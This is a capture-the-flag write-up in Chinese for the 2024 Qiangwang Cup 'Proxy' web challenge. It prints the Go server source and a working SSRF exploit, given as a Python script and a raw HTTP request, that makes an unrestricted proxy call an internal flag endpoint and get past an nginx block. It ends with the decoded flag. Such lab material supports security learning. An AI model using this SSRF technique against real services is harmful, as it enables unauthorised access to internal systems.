---
赛事: 强网杯（第八届）
年份: 2024
阶段: 初赛（线上赛，2024-11-02 起，赛程 32 小时）
题目: Proxy
方向: Web
来源: https://github.com/CTF-Archives/2024-qwbs8, https://cn-sec.com/archives/3354853.html, https://blog.s1um4i.com/2024-QWBCTF, https://jaspersec.top/posts/357825894.html, https://blog.xmcve.com/2024/11/04/强网杯2024-Writeup
抓取时间: 2026-12-13
完整度: 完整
---

# Proxy（Web · 强网杯 2024 初赛）

## 题面

> Proxy what you want

## 分析

一道 SSRF 送分题。gin 起了两组路由：

- `/v1/api/flag`：直接 `exec.Command("/readflag")` 并把结果回给我们 —— 这就是要打的目标；

- `/v2/api/proxy`：收 `{url, method, body, headers, follow_redirects}` 帮我们发任意 HTTP 请求。

`v1` 在前面被 nginx 挡了（对照 Proxy_revenge 的 `proxy.conf`：`location ~ /v1 { return 403; }`），但 `v2` 的代理没有任何目标限制 ⇒ 让 v2 去请求 `127.0.0.1:8769` 上的 v1 即可，**SSRF 绕过前端 ACL**。


### 服务端源码

```
package main

import (
    "bytes"
    "io"
    "net/http"
    "os/exec"

    "github.com/gin-gonic/gin"
)

type ProxyRequest struct {
    URL             string            `json:"url" binding:"required"`
    Method          string            `json:"method" binding:"required"`
    Body            string            `json:"body"`
    Headers         map[string]string `json:"headers"`
    FollowRedirects bool              `json:"follow_redirects"`
}

func main() {
    r := gin.Default()

    v1 := r.Group("/v1")
    {
        v1.POST("/api/flag", func(c *gin.Context) {
            cmd := exec.Command("/readflag")
            flag, err := cmd.CombinedOutput()
            if err != nil {
                c.JSON(http.StatusInternalServerError, gin.H{"status": "error", "message": "Internal Server Error"})
                return
            }
            c.JSON(http.StatusOK, gin.H{"flag": flag})
        })
    }

    v2 := r.Group("/v2")
    {
        v2.POST("/api/proxy", func(c *gin.Context) {
            var proxyRequest ProxyRequest
            if err := c.ShouldBindJSON(&proxyRequest); err != nil {
                c.JSON(http.StatusBadRequest, gin.H{"status": "error", "message": "Invalid request"})
                return
            }

            client := &http.Client{
                CheckRedirect: func(req *http.Request, via []*http.Request) error {
                    if !req.URL.IsAbs() {
                        return http.ErrUseLastResponse
                    }

                    if !proxyRequest.FollowRedirects {
                        return http.ErrUseLastResponse
                    }

                    return nil
                },
            }

            req, err := http.NewRequest(proxyRequest.Method, proxyRequest.URL, bytes.NewReader([]byte(proxyRequest.Body)))
            if err != nil {
                c.JSON(http.StatusInternalServerError, gin.H{"status": "error", "message": "Internal Server Error"})
                return
            }

            for key, value := range proxyRequest.Headers {
                req.Header.Set(key, value)
            }

            resp, err := client.Do(req)

            if err != nil {
                c.JSON(http.StatusInternalServerError, gin.H{"status": "error", "message": "Internal Server Error"})
                return
            }

            defer resp.Body.Close()

            body, err := io.ReadAll(resp.Body)
            if err != nil {
                c.JSON(http.StatusInternalServerError, gin.H{"status": "error", "message": "Internal Server Error"})
                return
            }

            c.Status(resp.StatusCode)
            for key, value := range resp.Header {
                c.Header(key, value[0])
            }

            c.Writer.Write(body)
            c.Abort()
        })
    }

    r.Run("127.0.0.1:8769")
}
```


## 利用步骤

一条 requests 就打完（响应里的 `flag` 字段是 base64）：

```
import requests
import json

url = "http://47.93.99.173:24678/v2/api/proxy"

headers = {
 "Content-Type": "application/json",
}

data = {
 "url": "http://localhost:8769/v1/api/flag",
 "method": "POST",
 "body": "",
 "headers": {},
 "follow_redirects": False,
}

response = requests.post(url, headers=headers, data=json.dumps(data))

print(response.text)
```


解码：

```
echo "ZmxhZ3s1ZjZiYjhjMC1iZmZlLTQxYTQtYTRjMC1kNTE1MGFmYTA1NTd9" | base64 -d
flag{5f6bb8c0-bffe-41a4-a4c0-d5150afa0557}⏎
```


原始 HTTP 包版本（照抄可直接打）：

```
POST /v2/api/proxy HTTP/1.1
Host: 123.56.219.14:28704
Cache-Control: max-age=0
Accept-Language: zh-CN,zh;q=0.9
Upgrade-Insecure-Requests: 1
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/128.0.6613.120 Safari/537.36
Accept: text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,image/apng,*/*;q=0.8,application/signed-exchange;v=b3;q=0.7
Content-Type: application/json
Accept-Encoding: gzip, deflate, br
Connection: keep-alive
Content-Length: 104

{
  "url": "http://127.0.0.1:8769/v1/api/flag",
  "method": "POST",
  "follow_redirects": true
}
```


## flag

`flag{5f6bb8c0-bffe-41a4-a4c0-d5150afa0557}`
